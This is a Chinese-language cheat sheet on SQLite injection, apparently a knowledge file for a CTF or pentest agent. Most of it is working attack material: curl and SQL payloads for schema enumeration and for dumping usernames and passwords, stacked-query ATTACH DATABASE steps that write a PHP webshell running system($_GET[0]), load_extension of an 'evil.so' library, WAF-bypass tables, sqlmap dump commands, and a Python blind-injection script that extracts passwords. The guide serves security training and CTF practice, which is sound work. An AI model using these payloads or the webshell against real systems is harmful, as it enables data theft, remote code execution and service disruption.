---
title: SQLite 注入
categories: ["web"]
topics: ["SQLite 注入", "sqlite_master 枚举", "ATTACH DATABASE 写文件", "布尔与时间盲注"]
signals: ["sqlite_master", "sqlite_version", "no such table", "ATTACH DATABASE", "load_extension"]
load_when: 报错含 no such table/SQLITE_ERROR 或技术栈为 sqlite3/PDO_SQLITE/better-sqlite3 时，需要枚举 schema、盲注或写文件落地。
---

# SQLite 注入

> **适用版本**：SQLite 3.x（`sqlite_schema` 别名需 3.33.0+，`pragma_table_info()` 需 3.16.0+，`VACUUM INTO` 需 3.27.0+，`WITH RECURSIVE` 需 3.8.3+）；驱动覆盖 PHP `SQLite3`/`PDO_SQLITE`、Python `sqlite3`、Go `mattn/go-sqlite3`、Node `better-sqlite3`
> **最后更新**：2026-12-05
> **覆盖**：schema 枚举、UNION 与堆叠的真实边界、ATTACH/VACUUM INTO 写文件、load_extension、布尔/报错/时间盲注、无回显 CTF 场景
> **参考**：SQLite 官方语言与 C 接口文档、OWASP WSTG、PortSwigger SQLi Cheat Sheet（见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：出现下列任一特征就优先怀疑 SQLite，而不是 MySQL/PostgreSQL。

- 报错是 `no such table: users`、`no such column: id`、`SQLITE_ERROR`、`unrecognized token`、`near "x": syntax error`；没有 MySQL 的 `You have an error in your SQL syntax ... at line N`，也没有 PG 的 `LINE 1:` 定位块。
- 注入 `'` 后 500/空白，`'--` 恢复；`' AND 1=1--` 与 `' AND 1=2--` 响应长度不同。
- 技术栈画像：CTF 单文件应用、Flask + `sqlite3`、PHP `SQLite3`/`PDO('sqlite:db.sqlite')`、Go `mattn/go-sqlite3`、Node `better-sqlite3`。
- 数字型参数 `1 AND 1=1` 直接生效：SQLite 类型宽松，`'1'` 与 `1` 常隐式转换。
- 语法差异：`#` 不是注释；`--` 后必须有空白；`||` 是字符串连接而非逻辑或。

**5 分钟命令清单**

```bash
# 1) 版本 + 当前库文件（UNION 回显或盲注都先拿这个）
curl -s "http://T/?id=1' UNION SELECT 1,sqlite_version(),3-- -"
curl -s "http://T/?id=1' UNION SELECT 1,(SELECT file FROM pragma_database_list LIMIT 1),3-- -"
# 2) 一次性拖表名（没有 information_schema）
curl -s "http://T/?id=0' UNION SELECT 1,group_concat(name,0x7c),3 FROM sqlite_master WHERE type='table'-- -"
# 3) 列名（3.16+ 表值函数，比解析 CREATE 语句稳）
curl -s "http://T/?id=0' UNION SELECT 1,group_concat(name,0x7c),3 FROM pragma_table_info('users')-- -"
# 4) 堆叠是否被驱动放过（看副作用，别看报错）
curl -s "http://T/?id=1';ATTACH DATABASE '/tmp/probe' AS p-- -"
# 5) 时间盲注可行性（先小值校准，别一上来打满）
time curl -s "http://T/?id=1' AND (SELECT count(*) FROM (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<200000) SELECT x FROM c))>0-- -"
```

| 现象 | 推断 |
| --- | --- |
| `no such table: sqlite_master` | 表名被过滤或语句被二次拼接，目标可能是别的库 |
| 报 `no such function: sleep` | 确认 SQLite，改用重查询/`randomblob` 做时间侧信道 |
| `UNION` 报列数不等 | 列数不对，用 `ORDER BY n` 二分 |
| `';` 后语句被静默丢弃 | 驱动只执行第一条（Python `sqlite3`、多数 PDO 预处理），堆叠不可用 |
| `ATTACH` 报 `unable to open database file` | 目录不可写或路径不存在，换 `/tmp`、上传目录、`/proc/self/cwd/` |
| `ATTACH` 报 `file is not a database` | 目标文件已存在且非 SQLite，换不存在的文件名 |

## 核心知识点

### 1. 元数据只有 sqlite_master（3.33+ 别名 sqlite_schema）

SQLite 没有 `information_schema`。库结构在 `sqlite_master`，字段固定为 `type,name,tbl_name,rootpage,sql`，`type` 取 `table/index/view/trigger`。

```sql
SELECT name, sql FROM sqlite_master WHERE type='table';      -- 建表语句直接暴露列名
SELECT name, type, "notnull", dflt_value FROM pragma_table_info('users');
SELECT name, sql FROM sqlite_master WHERE type='index' AND tbl_name='users';
SELECT name FROM sqlite_temp_master;                        -- 临时表在另一个 master
```

要点：`sqlite_master` 只列当前连接可见的库；`ATTACH` 进来的库要用 `<schema>.sqlite_master`。`sqlite_schema` 在 3.33.0 才存在，枚举脚本应优先 `sqlite_master`。

### 2. UNION 注入与列数对齐

SQLite 的 UNION 要求列数一致、类型宽松，定列数最快的方式是 `ORDER BY`：

```sql
1' ORDER BY 1-- -              -- 递增到报 "ORDER BY term out of range" 即为上界
1' UNION SELECT 1,2,3-- -      -- 数字占位，再逐个替换成函数
```

不必关心类型：动态类型下 `UNION SELECT sqlite_version(),2,3` 放在整型列也能回显。`group_concat` 无 MySQL 的 1024 字节截断，但受响应体限制，大结果用 `substr(...,1,200)` 分段。

```sql
SELECT group_concat(name,0x7c) FROM sqlite_master WHERE type='table';
SELECT hex(sql) FROM sqlite_master WHERE name='users';       -- 十六进制绕字面量检测
SELECT sql FROM sqlite_master WHERE name='users';            -- 列名未知时先拿 DDL
```

### 3. 堆叠的真实边界与 ATTACH 写文件

`sqlite3_exec` 支持多语句，但 Web 驱动大多只跑第一条，必须用副作用探测：

- Python `sqlite3`：`execute()` 报 `You can only execute one statement at a time`；`executescript()` 才支持多语句。
- PHP `PDO_SQLITE`：`query`/`prepare` 只执行第一条，后续静默丢弃（需实测具体版本）；`SQLite3::exec` 与 `query` 行为不同（需实测）。
- Go `mattn/go-sqlite3`：`db.Query` 只取第一条，`db.Exec` 走 `sqlite3_exec` 语义（需实测）。

```sql
-- 探针：ATTACH 会在首次写入时创建文件（0 字节也算），这是唯一可靠的堆叠证据
1';ATTACH DATABASE '/tmp/probe' AS p-- -
-- 落地 Webshell
1';ATTACH DATABASE '/var/www/html/s.php' AS p-- -
1';CREATE TABLE p.x(c TEXT)-- -
1';INSERT INTO p.x VALUES('<?php system($_GET[0]);?>')-- -
```

注意：文件头是 `SQLite format 3\0`，`<?php` 不在偏移 0，PHP 会先输出标签外字节再执行标签内代码；代码里的单引号用 `char(39)` 拼，或改用 `$_GET[0]` 免引号写法。`CREATE TABLE` 被过滤时可退化为 `VACUUM INTO`（3.27.0+）导出整库，或把 payload 编码进表名/视图的 DDL 文本（会原样写盘）。

### 4. load_extension（默认关闭）

```sql
SELECT load_extension('/tmp/evil.so');
-- not authorized        → 函数存在但 sqlite3_enable_load_extension 未调用
-- no such function      → 编译期 SQLITE_OMIT_LOAD_EXTENSION
```

判定用报错文本即可。要利用需先有任意文件写（LFI/上传/`ATTACH`）落 `.so`，且入口点导出 `sqlite3_extension_init` 或 `sqlite3_<name>_init`。`PRAGMA compile_options` 可直接确认是否 `OMIT_LOAD_EXTENSION`；`SQLITE_DBCONFIG_DEFENSIVE`（3.26+）下 ATTACH 写盘与改 schema 均被禁。

### 5. 盲注三件套：布尔、报错、时间

**布尔**（最稳，优先）：

```sql
1' AND substr((SELECT sql FROM sqlite_master WHERE name='users'),1,1)='C'-- -
1' AND unicode(substr((SELECT group_concat(name) FROM sqlite_master),1,1))>100-- -
```

**报错**（需错误页回显；SQLite 没有 `extractvalue`）：

```sql
1' AND 1=CAST((SELECT sql FROM sqlite_master WHERE name='users') AS INTEGER)-- -
-- 老版本只报 datatype mismatch、不泄露内容 → 直接转布尔
```

**时间**：无 `sleep()`，用重查询造延迟，先校准基线（同请求 5 次取均值，再放大到 3–5 秒差距）：

```sql
1' AND (SELECT count(*) FROM (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<200000) SELECT x FROM c))>0-- -
1' AND length(randomblob(200000000))>0-- -     -- 更短更"钝"
1' AND (SELECT CASE WHEN substr((SELECT sql FROM sqlite_master),1,1)='C' THEN length(randomblob(200000000)) ELSE 1 END)>0-- -
```

风险：重查询吃 CPU/内存，可能触发超时或被判 DoS；线上目标慎用。

## 攻击链与解题流程

### Step 1 确认方言与注入类型

**目的**：30 秒内把"疑似 SQLite"变成"确定 SQLite"，并确定是联合回显、报错回显还是纯盲注。
**命令**
```bash
curl -s "http://T/?id=1' AND 'a'||'b'='ab'-- -" | head -c 200    # || 是连接符
curl -s "http://T/?id=1' UNION SELECT sqlite_version(),2,3-- -"
curl -s "http://T/?id=1'" | grep -iE "sqlite|no such|syntax error"
```
**前提**：注入点可访问，`'` 能改变 SQL 语义。
**失败分支**：`'` 无变化 → 试数字型 `1 AND 1=1`；页面完全静态 → 换参数名或 POST/JSON body；回显被 `htmlspecialchars` → 数据仍可读，payload 里避开 `<>&`。

### Step 2 枚举 schema

**目的**：表名 → 列名 → 目标表定位，避免全库盲拖。
**命令**
```sql
0' UNION SELECT 1,group_concat(name,0x7c),3 FROM sqlite_master WHERE type='table'-- -
0' UNION SELECT 1,group_concat(name,0x7c),3 FROM pragma_table_info('users')-- -
0' UNION SELECT 1,group_concat(sql,0x7c),3 FROM sqlite_master WHERE type='table'-- -
```
**前提**：UNION 可用且列数已知。
**失败分支**：`group_concat` 被过滤 → `SELECT name FROM sqlite_master LIMIT 0,1` 逐条；`sqlite_master` 被 WAF → 试 `sqlite_schema`（3.33+）或 `pragma_table_info` 表值函数形态；分隔符被过滤 → `0x7c`/`char(124)`。

### Step 3 取数据

**目的**：抽出 flag 或凭据。
**命令**
```sql
0' UNION SELECT 1,(SELECT group_concat(username||0x3a||password,0x7c) FROM users),3-- -
1' AND substr((SELECT password FROM users LIMIT 1),1,1)='a'-- -       -- 纯盲注
1' AND unicode(substr((SELECT password FROM users LIMIT 1),1,1))>77-- -
```
**前提**：`LIMIT offset,count` 可用。
**失败分支**：字符集判断错 → 先 `unicode()` 二分定范围再逐位；多行 → `LIMIT 1 OFFSET n` 或 `group_concat` 后 `substr` 分段。

### Step 4 无回显升级：写文件落地

**目的**：完全无回显时直接把 payload 写成可访问文件。
**命令**
```sql
1';ATTACH DATABASE '/var/www/html/s.php' AS p-- -
1';CREATE TABLE p.x(c TEXT)-- -
1';INSERT INTO p.x VALUES('<?php system($_GET[0]);?>')-- -
```
**前提**：堆叠可用（Step 1 的 `ATTACH` 探针已确认有副作用）+ 目录可写。
**失败分支**：`unable to open database file` → 换 `/tmp`、上传目录、`/proc/self/cwd/`；`file is not a database` → 换不存在的文件名；堆叠不可用 → 无法 ATTACH，回到盲注或找 LFI 组合。

### Step 5 提权与横向

**目的**：从"读数据"升级到"执行/持久化"。
**命令**
```sql
SELECT load_extension('/tmp/evil.so');   -- 默认禁用，报 not authorized 即到边界
SELECT readfile('/etc/passwd');          -- 仅当应用注册了该 UDF
```
**前提**：可加载扩展，或应用注册了自定义 UDF；Web 进程对目标路径有权限。
**失败分支**：`no such function: readfile` → 没注册 UDF，改写文件方向；`not authorized` → 扩展加载被禁，检查防御模式（`PRAGMA trusted_schema`、`SQLITE_DBCONFIG_DEFENSIVE`）。

## 常见变体与绕过

| 维度 | 变体 | 对策 |
| --- | --- | --- |
| WAF 关键字 | `sqlite_master` 被拦 | 换 `sqlite_schema`（3.33+）、`pragma_table_info('t')`，或 `SELECT * FROM "sqlite_master"` |
| 空白/注释 | 空格被过滤 | `/**/`、`%09`、`%0a`、括号形态 `SELECT(1)` |
| 引号 | 单引号被转义 | 数字型注入；`0x7573657273`；`char(117,115,101,114,115)` |
| 逗号 | 逗号被过滤 | `LIMIT 1 OFFSET 0`；`substr(x FROM 1 FOR 1)` 不可用，改用 `LIKE`/`GLOB` |
| 比较符 | `=` 被过滤 | `LIKE`、`GLOB`、`IS`、`BETWEEN`、`unicode(...)>n` 二分 |
| 编码 | 双写/大小写 | 关键字大小写不敏感：`UnIoN SeLeCt`；`%55NION` 需后端二次解码，先测 |
| 权限 | 只读/防御模式 | `PRAGMA query_only=1` 时写操作报 `attempt to write a readonly database`；`SQLITE_DBCONFIG_DEFENSIVE` 禁 ATTACH 写盘 |
| 驱动 | 多语句被丢 | Python `execute` 单条；PHP `PDO` 静默丢弃；先做副作用探针 |
| 输出 | 回显被截断 | `substr(...,1,80)` 分段；`hex()` 输出避开引号与中文 |

补充：DDL 文本本身就是信道——`CREATE TABLE t_<数据>(x)` 会写进 `sqlite_master.sql` 与文件页，无 SELECT 回显时可先用它暂存再读回。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本要求 | 用途 | 备注 |
| --- | --- | --- | --- |
| sqlmap | ≥ 1.7 | 自动探测/UNION/盲注 | `--dbms=SQLite` 强制方言 |
| sqlite3 CLI | 3.x | 本地复现 payload、看 pragma 输出 | `.tables`/`.schema` |
| Python | 3.8+ | 盲注脚本 | 标准库 `sqlite3` 即可本地验证语义 |
| curl / Burp | 任意 | 手工打点、Intruder 跑字符集 | 关闭自动 URL 编码 |

```bash
sqlmap -u "http://T/?id=1" --dbms=SQLite --technique=U --batch --dump
sqlmap -u "http://T/?id=1" --dbms=SQLite -T users --columns --dump
sqlmap -u "http://T/?id=1" --dbms=SQLite --technique=B --threads=1 -C password --dump
```

```python
#!/usr/bin/env python3
# sqlite_blind.py —— 布尔盲注逐字符抽取，带重试
import sys, time, requests

URL, PARAM, TRUE_HINT = "http://T/", "id", "Welcome"
CHARSET = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_{}-"

def cond(expr: str) -> bool:
    payload = f"1' AND ({expr})-- -"
    for _ in range(3):
        try:
            return TRUE_HINT in requests.get(URL, params={PARAM: payload}, timeout=10).text
        except requests.RequestException:
            time.sleep(0.5)
    return False

def extract(expr: str, maxlen: int = 80) -> str:
    out = ""
    for pos in range(1, maxlen + 1):
        for ch in CHARSET:
            if cond(f"unicode(substr(({expr}),{pos},1))={ord(ch)}"):
                out += ch
                print(f"\r{out}", end="", flush=True)
                break
        else:
            break
    return out

if __name__ == "__main__":
    expr = sys.argv[1] if len(sys.argv) > 1 else "SELECT password FROM users LIMIT 1"
    print("baseline:", cond("1=1"), cond("1=2"))
    print("\nresult:", extract(expr))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `sqlite_schema` 当所有版本可用 | 老版本报 `no such table: sqlite_schema` | 先 `sqlite_version()`，<3.33 只用 `sqlite_master` |
| 以为 `;` 一定可堆叠 | 后续语句无声消失，页面正常 | 用 `ATTACH DATABASE '/tmp/x'` 看文件是否被创建 |
| `ATTACH` 写到已存在的非 DB 文件 | `file is not a database` | 目标路径先确认不存在，用随机文件名 |
| webshell 里用单引号 | `near "system": syntax error` | `char(39)` 拼引号，或 `$_GET[0]` 写法 |
| 时间盲注直接打满 | 目标 502/超时或封 IP | 先在本地同版本 SQLite 测延迟，再小值试探 |
| 误判 `||` 为逻辑或 | 条件恒真/恒假 | `SELECT 'a'||'b'` 应得 `ab` |
| `group_concat` 顺序不可控 | 表名顺序随机，脚本解析失败 | 子查询内 `ORDER BY name` 后 `group_concat` |
| 忽略 `query_only` | 写操作报 `attempt to write a readonly database` | `PRAGMA query_only` 读回值 |
| 回显截断误判无回显 | 只看到前半段 flag | `length()` 与 `substr` 分段核对总长 |

## 进阶方向

1. **UDF/扩展链**：研究 `sqlite3_extension_init` 入口与 `SQLITE_DBCONFIG_ENABLE_LOAD_EXTENSION` 组合，练"仅给任意文件写"时自编译最小 `.so` 完成命令执行。
2. **WAL/journal 取证**：`-wal`、`-shm`、`-journal` 可能残留已删数据与旧页，给了文件系统访问时应优先 dump 旁路文件。
3. **`VACUUM INTO` 与页级布局**：整库导出、页大小/page_count 差异做隐蔽信道，用于"只有文件读、没有 SQL 回显"。
4. **应用层 UDF 审计**：datasette、sqlite-utils、Django `create_function` 常注册 `readfile`/`writefile`，是实战最常见的"SQLite 版文件读写"。

## 参考来源

1. SQLite 官方 — ATTACH DATABASE — https://www.sqlite.org/lang_attach.html（访问于 2026-12-05）
2. SQLite 官方 — 内建标量函数（substr/unicode/hex/char/randomblob） — https://www.sqlite.org/lang_corefunc.html（访问于 2026-12-05）
3. SQLite 官方 — PRAGMA（table_info/database_list/compile_options） — https://www.sqlite.org/pragma.html（访问于 2026-12-05）
4. SQLite 官方 — C 接口 load_extension — https://www.sqlite.org/c3ref/load_extension.html（访问于 2026-12-05）
5. SQLite 官方 — VACUUM INTO — https://www.sqlite.org/lang_vacuum.html（访问于 2026-12-05）
6. OWASP — WSTG: Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection（访问于 2026-12-05）
7. PortSwigger — SQL injection cheat sheet — https://portswigger.net/web-security/sql-injection/cheat-sheet（访问于 2026-12-05）
8. Python 官方 — sqlite3 模块（单语句限制） — https://docs.python.org/3/library/sqlite3.html（访问于 2026-12-05）
